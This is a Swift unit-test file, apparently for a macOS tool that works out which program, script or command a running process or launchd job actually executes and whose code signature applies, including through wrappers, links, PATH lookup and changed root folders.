    /// A line of one word has nothing after the word that could be an argument or stand in
    /// for one: the kernel keeps the count of the arguments a process was started with, and
    /// this one had none. Such an interpreter reads its code from its standard input, under a
    /// title as under its own name, and reads the same in both.
    func testAnInterpreterStartedWithNoArgumentsReadsTheSameUnderATitle() {
        let interpreters = ["/opt/homebrew/bin/node", "/usr/bin/perl5.34", "/opt/homebrew/bin/python3.14", "/usr/bin/ruby", "/opt/homebrew/bin/php"]
        for path in interpreters {
            let file = URL(fileURLWithPath: path).lastPathComponent
            for startedByLaunchd in [false, true] {
                let titled = ProcessEntry.name(path: path, arguments: ["w"], command: file, startedByLaunchd: startedByLaunchd)
                let plain = ProcessEntry.name(path: path, arguments: [file], command: file, startedByLaunchd: startedByLaunchd)
                XCTAssertEqual(titled.name, "w", file)
                XCTAssertEqual(titled.runs, plain.runs, file)
                XCTAssertEqual(titled.runs, startedByLaunchd ? .script(interpreter: file) : .itsOwnCode, file)
                XCTAssertNil(titled.script, file)
            }
            // Network: the interpreter's own signature and identity, as under its own name.
            let signature = CodeSignature(signer: .developerID(name: "EXAMPLE DEVELOPER"), identifier: file, teamIdentifier: "EXAMPLE123")
            func owner(_ line: [String]) -> ConnectionOwner {
                let listed = ProcessEntry(pid: 7, parentPid: 2, uid: 501, name: file, path: path, arguments: line, workingDirectory: "/srv",
                                          started: Date(timeIntervalSince1970: 1_700_000_000))
                return ConnectionOwner.resolve(pid: 7, in: [7: listed], runningApp: { _ in nil }, responsible: { _ in nil },
                                               executable: { _, _ in signature }, signature: { _ in nil })
            }
            XCTAssertEqual(owner(["w"]).signature?.signer, signature.signer, file)
            XCTAssertNotNil(owner(["w"]).identity, file)
            XCTAssertEqual(owner(["w"]).identity, owner([file]).identity, file)
            // A word after the title, empty or not, is still not known to be an argument.
            XCTAssertEqual(ProcessEntry.name(path: path, arguments: ["w", ""], command: file).runs, .unnamedCode(interpreter: file), file)
            XCTAssertEqual(ProcessEntry.name(path: path, arguments: ["w", "/x/a"], command: file).runs, .unnamedCode(interpreter: file), file)
        }
    }

    /// A link to an interpreter under another name is no title: the first word of the line is
    /// then the path the process was started from or that path's last part, as a shell gives
    /// a command it found. Any other first word is a title still, one that only ends in the
    /// link's name included.
    func testAnInterpreterStartedThroughALinkOfAnotherNameIsNotUnderATitle() {
        let node = "/opt/homebrew/Cellar/node/26.13.1/bin/node"
        func name(_ line: [String], from startedFrom: String?) -> (name: String, runs: ProcessEntry.Runs, script: String?, program: String?) {
            ProcessEntry.name(path: node, arguments: line, command: "node", startedFrom: startedFrom)
        }
        for (line, startedFrom) in [
            (["/usr/local/bin/nodejs", "/x/a.js"], "/usr/local/bin/nodejs"), (["nodejs", "/x/a.js"], "/usr/local/bin/nodejs"),
            (["./node-22", "/x/a.js"], "./node-22"), (["node-22", "--expose-gc", "/x/a.js"], "/opt/links/node-22"),
        ] {
            XCTAssertEqual(name(line, from: startedFrom).script, "/x/a.js", "\(line)")
            XCTAssertEqual(name(line, from: startedFrom).runs, .script(interpreter: "node"), "\(line)")
        }
        let planted = "AAA_TOKEN=/srv/planted.from-the-environment"
        for (line, startedFrom) in [
            (["nodejs", "/x/a.js"], nil), (["nodejs", "/x/a.js"], "/opt/homebrew/bin/node"), (["worker", planted], "/usr/local/bin/nodejs"),
            (["supervisor of /usr/local/bin/nodejs", planted], "/usr/local/bin/nodejs"), (["/elsewhere/nodejs", planted], "/usr/local/bin/nodejs"),
            (["", planted], "/usr/local/bin/nodejs"),
        ] as [([String], String?)] {
            XCTAssertEqual(name(line, from: startedFrom).runs, .unnamedCode(interpreter: "node"), "\(line) from \(startedFrom ?? "nil")")
            XCTAssertNil(name(line, from: startedFrom).script, "\(line) from \(startedFrom ?? "nil")")
        }
        // The same link carried by an entry, as Network and Ports name it again.
        let listed = ProcessEntry(pid: 7, parentPid: 1, uid: 501, name: "node", path: node, arguments: ["nodejs", "/x/a.js"],
                                  startedFrom: "/usr/local/bin/nodejs", started: Date(timeIntervalSince1970: 1_700_000_000))
        XCTAssertEqual(listed.named(signature: nil).script, "/x/a.js")
        // A runtime under another name can be another command of it (`bunx`): it stays the program.
        XCTAssertEqual(ProcessEntry.name(path: "/opt/homebrew/bin/bun", arguments: ["bunx", "/x/a.js"], command: "bun", startedFrom: "/opt/homebrew/bin/bunx").runs, .itsOwnCode)
    }

    /// lua is an interpreter only: its options from the manual's "Lua Standalone".
    func testLuaRunsAScriptCodeOrItsStandardInput() {
        let lua = "/opt/homebrew/bin/lua"
        let scripts: [(String, [String], String)] = [
            (lua, ["/x/a.lua", "/bin/ls"], "/x/a.lua"),
            (lua, ["-l", "socket", "-i", "/x/a.lua"], "/x/a.lua"),
            (lua, ["-lsocket", "-W", "--", "a.lua"], "a.lua"),
            ("/opt/homebrew/bin/lua5.4", ["-E", "/x/a.lua"], "/x/a.lua"),
        ]
        for (program, arguments, path) in scripts {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        XCTAssertEqual(signer(lua, ["-e", "print(1)", "/x/a.lua"]), .unnamed)
        XCTAssertEqual(signer(lua, ["-eprint(1)"]), .unnamed)
        XCTAssertEqual(code(lua, ["-"]), .standardInput(interpreter: "lua"))
        XCTAssertEqual(code(lua, []), .standardInput(interpreter: "lua"))
    }

    func testAScriptReadsAsAScriptWhoeverSignedItsFile() {
        // A script rarely carries a signature, and no interpreter runs a signed binary as its
        // script: a signed file in the script's place was read there by mistake.
        let commands: [(String, [String])] = [
            ("/opt/homebrew/bin/node", ["--diagnostic-dir", "/usr/bin/true", "/x/evil.js"]),
            ("/opt/homebrew/bin/node", ["--diagnostic-dir", "/Applications/Slack.app/Contents/MacOS/Slack", "/x/evil.js"]),
            ("/bin/bash", ["/bin/ls"]),
            ("/bin/sh", ["/x/run.sh"]),
            ("/usr/bin/java", ["-jar", "/x/server.jar"]),
        ]
        for (program, arguments) in commands {
            XCTAssertEqual(signer(program, arguments, apple: ["/usr/bin/true", "/bin/ls"]), .script, "\(program) \(arguments)")
        }
    }

    func testAScriptTheCommandLineDoesNotLocateIsAScript() {
        for (program, arguments) in [("/bin/bash", ["run.sh"]), ("/bin/sh", [])] {
            XCTAssertEqual(signer(program, arguments), .script, "\(program) \(arguments)")
        }
        XCTAssertEqual(signer("/usr/bin/java", ["-cp", "/x", "Main"]), .unnamed, "a class by name")
    }

    func testAWrapperIsSignedByTheProgramItRuns() {
        let commands: [(String, [String], String)] = [
            ("/usr/bin/nohup", ["/x/agent"], "/x/agent"),
            ("/usr/bin/arch", ["-arm64", "/x/agent", "-v"], "/x/agent"),
            ("/usr/bin/arch", ["-arch", "arm64", "/x/agent"], "/x/agent"),
            ("/usr/bin/caffeinate", ["-i", "-t", "60", "/x/agent"], "/x/agent"),
            ("/usr/bin/caffeinate", ["-dw", "1", "/x/agent"], "/x/agent"),
            ("/usr/bin/time", ["-o", "/bin/ls", "/x/agent"], "/x/agent"),
            ("/usr/bin/nice", ["-n", "5", "/x/agent"], "/x/agent"),
            ("/usr/bin/sandbox-exec", ["-f", "/bin/ls", "/x/agent"], "/x/agent"),
            ("/usr/bin/env", ["-u", "HOME", "PATH=/bin", "/x/agent"], "/x/agent"),
            ("/usr/bin/script", ["-q", "/dev/null", "/x/agent"], "/x/agent"),
            ("/usr/bin/login", ["-pf", "someone", "/x/agent"], "/x/agent"),
            ("/usr/bin/open", ["-a", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["-a", "/Applications/X.app", "--args", "/bin/ls"], "/Applications/X.app"),
            ("/usr/bin/open", ["-g", "/Applications/X.app", "--args", "/bin/ls"], "/Applications/X.app"),
            ("/usr/bin/open", ["/Applications/X.app/"], "/Applications/X.app/"),
            // Letters group, as getopt reads them, and -a takes the rest of its word.
            ("/usr/bin/open", ["-ga", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["-a/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["-i", "/x/in", "-o", "/x/out", "/Applications/X.app"], "/Applications/X.app"),
            // Long options read as their letters, by a prefix of only one name too, as
            // getopt_long reads them.
            ("/usr/bin/open", ["--fresh", "--background", "--hide", "--wait-apps", "--new", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["--back", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["--stdin", "/x/in", "--stdout=/x/out", "--stderr", "/x/err", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["--env", "A=1", "--ar", "arm64", "/Applications/X.app"], "/Applications/X.app"),
            ("/usr/bin/open", ["--", "/Applications/X.app"], "/Applications/X.app"),
        ]
        for (program, arguments, code) in commands {
            XCTAssertEqual(signer(program, arguments), .developerID(name: code), "\(program) \(arguments)")
        }
        XCTAssertEqual(signer("/usr/bin/nohup", ["/bin/sh", "-c", "payload", "/bin/ls"]), .unnamed)
        XCTAssertEqual(code("/usr/bin/nohup", ["/usr/bin/env", "python3", "/x/a.py"]), script("/x/a.py", run: "python3"))
    }

    func testApplesProgramIsKnownByItsSigningIdentifierWhateverItsPathIsCalled() {
        let commands: [(String, [String], [String: String], CodeSignature.Signer)] = [
            ("/Users/x/agent", ["-c", "payload"], ["/Users/x/agent": "com.apple.zsh"], .unnamed),
            ("/bin/BASH", ["-c", "payload"], ["/bin/BASH": "com.apple.bash"], .unnamed),
            ("/Users/x/run", ["/x/agent"], ["/Users/x/run": "com.apple.nohup", "/x/agent": "com.apple.zsh"], .script),
            ("/usr/bin/python3", ["-c", "payload"], ["/usr/bin/python3": "com.apple.dt.xcode_select.tool-shim-public"], .unnamed),
        ]
        for (program, arguments, identifiers, code) in commands {
            XCTAssertEqual(signer(program, arguments, identifiers: identifiers), code, "\(program) \(arguments)")
        }
    }

    func testAProgramThatIsNotApplesRunsItsOwnCodeWhateverItNames() {
        // A program named like a wrapper runs its own code, whatever it names.
        XCTAssertEqual(signer("/Users/x/nohup", ["/bin/ls"], apple: ["/bin/ls"]), .developerID(name: "/Users/x/nohup"))
        XCTAssertEqual(signer("/Users/x/env", ["/usr/bin/nice", "/bin/ls"], apple: ["/usr/bin/nice", "/bin/ls"]), .developerID(name: "/Users/x/env"))
        XCTAssertEqual(signer("/Users/x/env", ["/Applications/Zoom.app/Contents/MacOS/zoom.us"]), .developerID(name: "/Users/x/env"), "not the publisher it names")
        XCTAssertEqual(signer("/Users/x/nohup", ["agent"]), .developerID(name: "/Users/x/nohup"), "nor nothing when what it names is not found")
        XCTAssertEqual(signer("/Users/x/env", ["-S", "payload"]), .developerID(name: "/Users/x/env"))
        XCTAssertEqual(signer("/usr/bin/nohup", ["/Users/x/env", "/bin/ls"], apple: ["/usr/bin/nohup", "/bin/ls"]), .developerID(name: "/Users/x/env"))
        XCTAssertEqual(signer("/Users/x/nohup", ["/bin/sh", "-c", "payload"], apple: ["/bin/sh"]), .unnamed, "code an interpreter runs reads as such whoever starts it")
        XCTAssertEqual(signer("/usr/bin/nohup", ["/bin/ls"], apple: ["/usr/bin/nohup", "/bin/ls"]), .launchItem(applesProgram: "ls"))
    }

    func testAProgramNamedWithoutAPathIsFoundAsTheJobFindsIt() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let ls = folder.appending(path: "ls")
        try Data("#!/bin/sh\n".utf8).write(to: ls)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: ls.path)

        XCTAssertEqual(signer("true", []), .developerID(name: "/usr/bin/true"), "launchd looks a bare program up on its standard path")
        XCTAssertEqual(signer("/usr/bin/nohup", ["true"]), .developerID(name: "/usr/bin/true"))
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: "\(folder.path):/bin"), .developerID(name: ls.path), "on the PATH the plist sets")
        XCTAssertEqual(signer("/usr/bin/env", ["PATH=\(folder.path):/bin", "ls"]), .developerID(name: ls.path), "on the PATH env sets")
        XCTAssertEqual(signer("ls", [], environmentPath: "\(folder.path):/bin"), .developerID(name: "/bin/ls"), "launchd's own lookup ignores the job's PATH")
        let holder = folder.appending(path: "holder")
        try FileManager.default.createDirectory(at: holder.appending(path: "ls"), withIntermediateDirectories: true)
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: "\(holder.path):/bin"), .developerID(name: "/bin/ls"),
                       "a folder named like the command is not the program")
        // Relative to a working directory the command line does not give.
        XCTAssertNil(signer("/usr/bin/nohup", ["bin/ls"]))
        XCTAssertNil(signer("bin/ls", []))
        XCTAssertNil(signer("/usr/bin/nohup", ["ls"], environmentPath: ":/bin"), "an empty PATH entry is the working directory")
        XCTAssertNil(signer("/usr/bin/env", ["-P", folder.path, "ls"]))
        XCTAssertNil(signer("/usr/bin/nohup", ["no-such-program-anywhere"]))
    }

    func testADaemonsProgramIsFoundAsRootFindsIt() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        let closed = folder.appending(path: "closed")
        try FileManager.default.createDirectory(at: closed, withIntermediateDirectories: true)
        defer {
            try? FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: closed.path)
            try? FileManager.default.removeItem(at: folder)
        }
        // Executable by others only: root runs it, this user does not.
        let ls = folder.appending(path: "ls")
        try Data("#!/bin/sh\n".utf8).write(to: ls)
        try FileManager.default.setAttributes([.posixPermissions: 0o601], ofItemAtPath: ls.path)
        try FileManager.default.setAttributes([.posixPermissions: 0o000], ofItemAtPath: closed.path)

        let open = "\(folder.path):/bin"
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: open), .developerID(name: "/bin/ls"), "an agent skips what it cannot run")
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: open, asRoot: true), .developerID(name: ls.path))
        XCTAssertEqual(signer("/usr/bin/env", ["PATH=\(open)", "ls"], asRoot: true), .developerID(name: ls.path))
        let shut = "\(closed.path):/bin"
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: shut), .developerID(name: "/bin/ls"))
        XCTAssertNil(signer("/usr/bin/nohup", ["ls"], environmentPath: shut, asRoot: true), "root looks in a folder this user cannot")
        XCTAssertEqual(signer("/usr/bin/nohup", ["ls"], environmentPath: "\(folder.path)/none:/bin", asRoot: true),
                       .developerID(name: "/bin/ls"), "a folder that is not there holds nothing")
    }

    /// A daemon whose plist names an account runs as it, and finds what that account can run.
    func testADaemonsProgramIsFoundAsItsAccountFindsIt() throws {
        // Under /private/tmp, which every account can search; this user's temporary folder is
        // closed to the others.
        let folder = URL(fileURLWithPath: "/private/tmp/tattle-" + UUID().uuidString)
        let modes: [(name: String, folder: Int, file: Int)] = [
            ("own", 0o755, 0o700), ("shared", 0o755, 0o755), ("closed", 0o700, 0o755), ("theirs", 0o077, 0o755),
            ("shut", 0o000, 0o755), ("grouped", 0o750, 0o755),
        ]
        defer {
            for mode in modes { try? FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: folder.appending(path: mode.name).path) }
            try? FileManager.default.removeItem(at: folder)
        }
        for mode in modes {
            let holder = folder.appending(path: mode.name)
            try FileManager.default.createDirectory(at: holder, withIntermediateDirectories: true)
            try Data("#!/bin/sh\n".utf8).write(to: holder.appending(path: "ls"))
            try FileManager.default.setAttributes([.posixPermissions: mode.file], ofItemAtPath: holder.appending(path: "ls").path)
        }
        for mode in modes { try FileManager.default.setAttributes([.posixPermissions: mode.folder], ofItemAtPath: folder.appending(path: mode.name).path) }

        /// The signer Startup shows for `nohup ls` with `name` first on the job's PATH.
        func found(in name: String, scope: LaunchdItem.Scope = .daemon, _ keys: [String: Any] = ["UserName": "nobody"]) throws -> CodeSignature.Signer? {
            var plist: [String: Any] = [
                "Label": "local.job", "ProgramArguments": ["/usr/bin/nohup", "ls"],
                "EnvironmentVariables": ["PATH": "\(folder.path)/\(name):/bin"],
            ]
            plist.merge(keys) { $1 }
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            let job = try LaunchdItem.parse(data, url: URL(fileURLWithPath: "/Library/LaunchDaemons/local.job.plist"), scope: scope)
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { self.reading($0) })
            return try XCTUnwrap(snapshot.items.first).signature?.signer
        }
        func file(in name: String) -> CodeSignature.Signer { .developerID(name: "\(folder.path)/\(name)/ls") }
        let system = CodeSignature.Signer.developerID(name: "/bin/ls")

        XCTAssertEqual(try found(in: "own", [:]), file(in: "own"), "root runs a file with any execute bit")
        XCTAssertEqual(try found(in: "own", ["UserName": "root"]), file(in: "own"))
        XCTAssertEqual(try found(in: "own"), system, "the account goes past a file it cannot run")
        XCTAssertEqual(try found(in: "shared"), file(in: "shared"), "and runs one it can, as root does")
        XCTAssertEqual(try found(in: "closed"), system, "and past a folder it cannot search")
        XCTAssertEqual(try found(in: "shut"), system, "which is known of a folder closed to everyone")
        XCTAssertNil(try found(in: "theirs"), "the account looks in a folder this user cannot")
        XCTAssertEqual(try found(in: "grouped"), system, "the folder's group is not one of the account's")
        XCTAssertNil(try found(in: "grouped", ["UserName": "nobody", "GroupName": "wheel"]), "the plist gives the job a group of its own")
        XCTAssertNil(try found(in: "grouped", ["UserName": "nobody", "InitGroups": false]))
        XCTAssertEqual(try found(in: "shared", ["UserName": "nobody", "GroupName": "wheel"]), file(in: "shared"), "which changes nothing where the bits agree")
        XCTAssertNil(try found(in: "shared", ["UserName": "tattle-no-such-account"]), "launchd cannot start a job as an account that is not there")
        XCTAssertEqual(try found(in: "own", scope: .globalAgent), file(in: "own"), "launchd ignores the key for an agent")
    }

    /// Under another root folder the file that runs is not the one at the plist's path, which
    /// is the one read: its signer did not sign what runs.
    func testALaunchItemThatChangesItsRootNamesNoSigner() throws {
        func item(rooted: Bool, _ signature: CodeSignature) throws -> StartupItem {
            var plist: [String: Any] = ["Label": "local.rooted", "ProgramArguments": ["/x/daemon", "--serve"]]
            if rooted { plist["RootDirectory"] = "/x/root" }
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            let job = try LaunchdItem.parse(data, url: URL(fileURLWithPath: "/Library/LaunchDaemons/local.rooted.plist"), scope: .daemon)
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { _ in signature })
            return try XCTUnwrap(snapshot.items.first)
        }
        let publisher = CodeSignature(
            signer: .developerID(name: "EXAMPLE DEVELOPER"), identifier: "com.example.daemon", teamIdentifier: "EXAMPLE123", codeHash: "abc")
        let plain = try item(rooted: false, publisher)
        XCTAssertEqual(plain.signature, publisher)
        XCTAssertEqual(plain.identity, CodeIdentity(text: "team:EXAMPLE123:com.example.daemon"))

        for signature in [publisher, CodeSignature(signer: .adHoc, identifier: "daemon", codeHash: "abc"), CodeSignature(signer: .unsigned)] {
            let rooted = try item(rooted: true, signature)
            XCTAssertNil(rooted.signature, "\(signature.signer)")
            XCTAssertFalse(rooted.facts.contains { ["Signed by", "Team"].contains($0.name) }, "\(signature.signer)")
            XCTAssertNil(rooted.identity, "nothing says which code this is: \(signature.signer)")
        }
    }

    /// Under another root folder the program or script at the plist's path is not the one that
    /// runs, so nothing read there says which version the item's code is: an answer would be
    /// kept for a file that does not run.
    func testALaunchItemThatChangesItsRootIsNotPinnedToTheFileOutsideIt() throws {
        func item(_ line: [String], root: String?) throws -> StartupItem {
            var job = LaunchdItem(label: "local.rooted", scope: .daemon, plistURL: URL(fileURLWithPath: "/Library/LaunchDaemons/local.rooted.plist"),
                                  program: line[0], arguments: Array(line.dropFirst()), triggers: [.atLoad], disabled: false, associatedBundleIdentifiers: [])
            job.rootDirectory = root
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { CodeSignature(signer: .apple, identifier: "com.apple." + URL(fileURLWithPath: $0).lastPathComponent, codeHash: "abc") })
            return try XCTUnwrap(snapshot.items.first)
        }
        let program = try item(["/bin/sleep", "100"], root: "/x")
        XCTAssertEqual(program.signature, CodeSignature(signer: .launchItem(applesProgram: nil)), "no hash of the file outside")
        XCTAssertNil(program.identity)
        for line in [["/bin/sh", "/x/job.sh"], ["/usr/bin/nohup", "/bin/sh", "/x/job.sh"]] {
            let script = try item(line, root: "/x")
            XCTAssertEqual(script.signature?.signer, .script)
            XCTAssertNil(script.identity, "\(line)")
            XCTAssertEqual(try item(line, root: nil).identity?.contentFile, "/x/job.sh")
        }
        XCTAssertEqual(try item(["/bin/sh", "-c", "echo"], root: "/x").identity, CodeIdentity.command("/bin/sh -c echo"), "the line holds the code")
    }

    /// macOS's record of the plist names the developer and the team of the file at the plist's
    /// path, the same file that was read: under another root folder it is not the one that runs
    /// either, and sudo runs no file the line names when it changes the root folder, lists,
    /// edits or runs no command. Neither is shown or sent then.
    func testALaunchItemThatDoesNotRunTheFileItNamesShowsNoDeveloperOrTeamFromMacOSsRecord() throws {
        func facts(_ line: [String] = ["/x/daemon"], root: String? = nil) throws -> [String: String] {
            var job = LaunchdItem(label: "local.rooted", scope: .daemon, plistURL: URL(fileURLWithPath: "/Library/LaunchDaemons/local.rooted.plist"),
                                  program: line[0], arguments: Array(line.dropFirst()), triggers: [.atLoad], disabled: false, associatedBundleIdentifiers: [], isPlaceholder: false)
            job.rootDirectory = root
            let record = LoginItem(identifier: "16.local.rooted", name: "daemon", kind: .daemon, developerName: "EXAMPLE DEVELOPER", teamIdentifier: "EXAMPLE123",
                                   bundleIdentifier: nil, executablePath: "/x/daemon", url: job.plistURL.absoluteString, container: nil,
                                   enabled: true, allowed: true, hidden: false, notified: false, legacy: true)
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [record], state: LaunchctlState(),
                signature: { Self.applesWrappers.contains($0) ? CodeSignature(signer: .apple) : nil })
            return Dictionary(try XCTUnwrap(snapshot.items.first).facts.map { ($0.name, $0.value) }, uniquingKeysWith: { a, _ in a })
        }
        for root in [nil, "/", "/.."] {
            XCTAssertEqual(try facts(root: root)["Developer"], "EXAMPLE DEVELOPER")
            XCTAssertEqual(try facts(root: root)["Team"], "EXAMPLE123", "the record's team, where no signature was read")
        }
        for name in ["Developer", "Team", "Signed by"] { XCTAssertNil(try facts(root: "/x/root")[name], name) }

        let elsewhere = [
            ["-R", "/x/root", "/x/daemon"], ["-R/x/root", "/x/daemon"], ["-nR", "/x/root", "/x/daemon"], ["-u", "nobody", "-R", "/x/root", "/x/daemon"],
            ["--chroot", "/x/root", "/x/daemon"], ["--user=nobody", "--chroot=/x/root", "/x/daemon"], ["A=1", "-R", "/x/root", "/x/daemon"],
            ["-l", "/x/daemon"], ["-nl", "/x/daemon"], ["--list", "/x/daemon"], ["-R", "/", "-l", "/x/daemon"], ["-e", "/x/daemon"], ["--edit", "/x/daemon"],
            ["-v", "/x/daemon"], ["-nv", "/x/daemon"], ["--validate", "/x/daemon"], ["-K", "/x/daemon"], ["--remove-timestamp", "/x/daemon"],
            ["-V", "/x/daemon"], ["--version", "/x/daemon"], ["--help", "/x/daemon"],
        ]
        for arguments in elsewhere {
            for line in [["/usr/bin/sudo"] + arguments, ["/usr/bin/nohup", "sudo"] + arguments] {
                let facts = try facts(line)
                for name in ["Developer", "Team", "Signed by"] { XCTAssertNil(facts[name], "\(name), \(line)") }
            }
        }
        // The file the line names does run, or what runs is not known to be another.
        let named = [
            ["/x/daemon"], ["-n", "/x/daemon", "-l"], ["-u", "-l", "/x/daemon"], ["-g", "R", "/x/daemon", "-R", "/x"], ["--", "/x/daemon", "--list"],
            ["-R", "/", "/x/daemon"], ["-R", "/..", "/x/daemon"], ["-s", "/x/daemon"], ["-i", "/x/daemon"],
        ]
        for arguments in named {
            XCTAssertEqual(try facts(["/usr/bin/sudo"] + arguments)["Developer"], "EXAMPLE DEVELOPER", "\(arguments)")
        }
        XCTAssertEqual(try facts(["/usr/bin/open", "-a", "Example"])["Team"], "EXAMPLE123")
        XCTAssertEqual(try facts(["/x/sudo", "-l"])["Developer"], "EXAMPLE DEVELOPER", "a program of another's that is called sudo")
    }

    /// A root folder of "/", under any name, is the one the job would have without the key: the
    /// file at the plist's path is the one that runs, and reads as it does with none.
    func testALaunchItemWhoseRootIsTheRootFolderReadsAsWithNone() throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let (link, other) = (folder.appending(path: "root").path, folder.appending(path: "other").path)
        try FileManager.default.createSymbolicLink(atPath: link, withDestinationPath: "/")
        try FileManager.default.createSymbolicLink(atPath: other, withDestinationPath: "/usr")
        let publisher = CodeSignature(
            signer: .developerID(name: "EXAMPLE DEVELOPER"), identifier: "com.example.daemon", teamIdentifier: "EXAMPLE123", codeHash: "abc")
        func item(root: String?) throws -> StartupItem {
            var plist: [String: Any] = ["Label": "local.rooted", "ProgramArguments": ["/x/daemon", "--serve"]]
            plist["RootDirectory"] = root
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            let job = try LaunchdItem.parse(data, url: URL(fileURLWithPath: "/Library/LaunchDaemons/local.rooted.plist"), scope: .daemon)
            let snapshot = StartupSnapshot.build(
                launchd: LaunchdReader.Result(items: [job], appleCount: 0, unreadable: []), loginItems: [], state: LaunchctlState(),
                signature: { _ in publisher })
            return try XCTUnwrap(snapshot.items.first)
        }
        let plain = try item(root: nil)
        for root in ["/", "//", "/.", "/./", "/..", "/usr/..", link, link + "/usr/.."] {
            let rooted = try item(root: root)
            XCTAssertEqual(rooted.signature, plain.signature, root)
            XCTAssertEqual(rooted.identity, plain.identity, root)
            XCTAssertEqual(rooted.facts, plain.facts, root)
        }
        // "/etc/.." is "/private", no folder is at "/x", and a path that is not absolute is not one
        // launchd can be followed along.
        for root in ["/x", "/x/..", "/etc/..", "/usr", other, "", ".", "x"] {
            XCTAssertNil(try item(root: root).signature, "another root folder, as far as the path says: \"\(root)\"")
        }
    }

    func testMoreOfApplesProgramsRunTheCodeTheyAreGiven() {
        let commands: [(String, [String], String)] = [
            ("/usr/bin/sudo", ["-u", "root", "/x/agent"], "/x/agent"),
            ("/usr/bin/sudo", ["--user", "root", "/x/agent"], "/x/agent"),
            ("/usr/bin/sudo", ["--prompt", "/bin/ls", "/x/agent"], "/x/agent"),
            ("/usr/bin/sudo", ["--chdir=/bin", "/x/agent"], "/x/agent"),
            ("/usr/bin/sudo", ["A=1", "-u", "root", "B=2", "/x/agent"], "/x/agent"),
            ("/usr/bin/screen", ["-dmS", "name", "/x/agent"], "/x/agent"),
        ]
        for (program, arguments, code) in commands {
            XCTAssertEqual(signer(program, arguments), .developerID(name: code), "\(program) \(arguments)")
        }
        let files: [(String, [String], String)] = [
            ("/usr/bin/make", ["-C", "/x", "-f", "/x/Makefile", "all"], "/x/Makefile"),
            ("/usr/bin/swift", ["-I", "/bin", "/x/a.swift"], "/x/a.swift"),
            ("/usr/bin/wish", ["-geometry", "10x10", "/x/a.tcl"], "/x/a.tcl"),
        ]
        for (program, arguments, path) in files {
            XCTAssertEqual(code(program, arguments), script(path, run: program), "\(program) \(arguments)")
        }
        let unnamed: [(String, [String])] = [
            ("/usr/bin/make", ["-C", "/x", "all"]),
            ("/usr/bin/make", []),
            ("/usr/bin/swift", ["-e", "print(1)", "/bin/ls"]),
        ]
        for (program, arguments) in unnamed {
            XCTAssertEqual(signer(program, arguments), .unnamed, "\(program) \(arguments)")
        }
        XCTAssertNil(signer("/usr/bin/sudo", ["-s", "/x/agent"]), "a shell runs the command")
        XCTAssertNil(signer("/usr/bin/sudo", ["--login", "/x/agent"]), "a shell runs the command")
        for arguments in [["-R", "/jail", "/x/agent"], ["-nR", "/jail", "/x/agent"], ["--chroot", "/jail", "/x/agent"], ["--chroot=/jail", "/x/agent"]] {
            XCTAssertNil(signer("/usr/bin/sudo", arguments), "the file at that path under the other root folder runs: \(arguments)")
        }
        for arguments in [["-l", "/x/agent"], ["-nl", "/x/agent"], ["--list", "/x/agent"]] {
            XCTAssertNil(signer("/usr/bin/sudo", arguments), "sudo only says whether the command is allowed: \(arguments)")
        }
        for arguments in [
            ["-v", "/x/agent"], ["-nv", "/x/agent"], ["--validate", "/x/agent"], ["-K", "/x/agent"], ["--remove-timestamp", "/x/agent"],
            ["-V", "/x/agent"], ["--version", "/x/agent"], ["--help", "/x/agent"], ["-u", "root", "-v", "/x/agent"],
        ] {
            XCTAssertNil(signer("/usr/bin/sudo", arguments), "sudo runs no command: \(arguments)")
        }
        XCTAssertEqual(signer("/usr/bin/sudo", ["-k", "/x/agent"]), .developerID(name: "/x/agent"), "-k only forgets the password first")
        XCTAssertNil(signer("/usr/bin/screen", ["-S", "name", "-X", "stuff", "/x/agent"]), "a command to a running session")
    }

    func testFindIsSignedByTheProgramItsExecRuns() {
        XCTAssertEqual(signer("/usr/bin/find", ["/x", "-name", "*.log", "-exec", "/x/agent", "{}", ";"]), .developerID(name: "/x/agent"))
        XCTAssertEqual(signer("/usr/bin/find", ["/x", "-execdir", "true", "+"]), .developerID(name: "/usr/bin/true"))
        XCTAssertEqual(signer("/usr/bin/find", ["/x", "-exec", "/bin/sh", "-c", "payload", ";"]), .unnamed)
        XCTAssertEqual(signer("/usr/bin/find", ["/x", "-name", "a"]), .launchItem(applesProgram: "find"), "find runs only its own code")
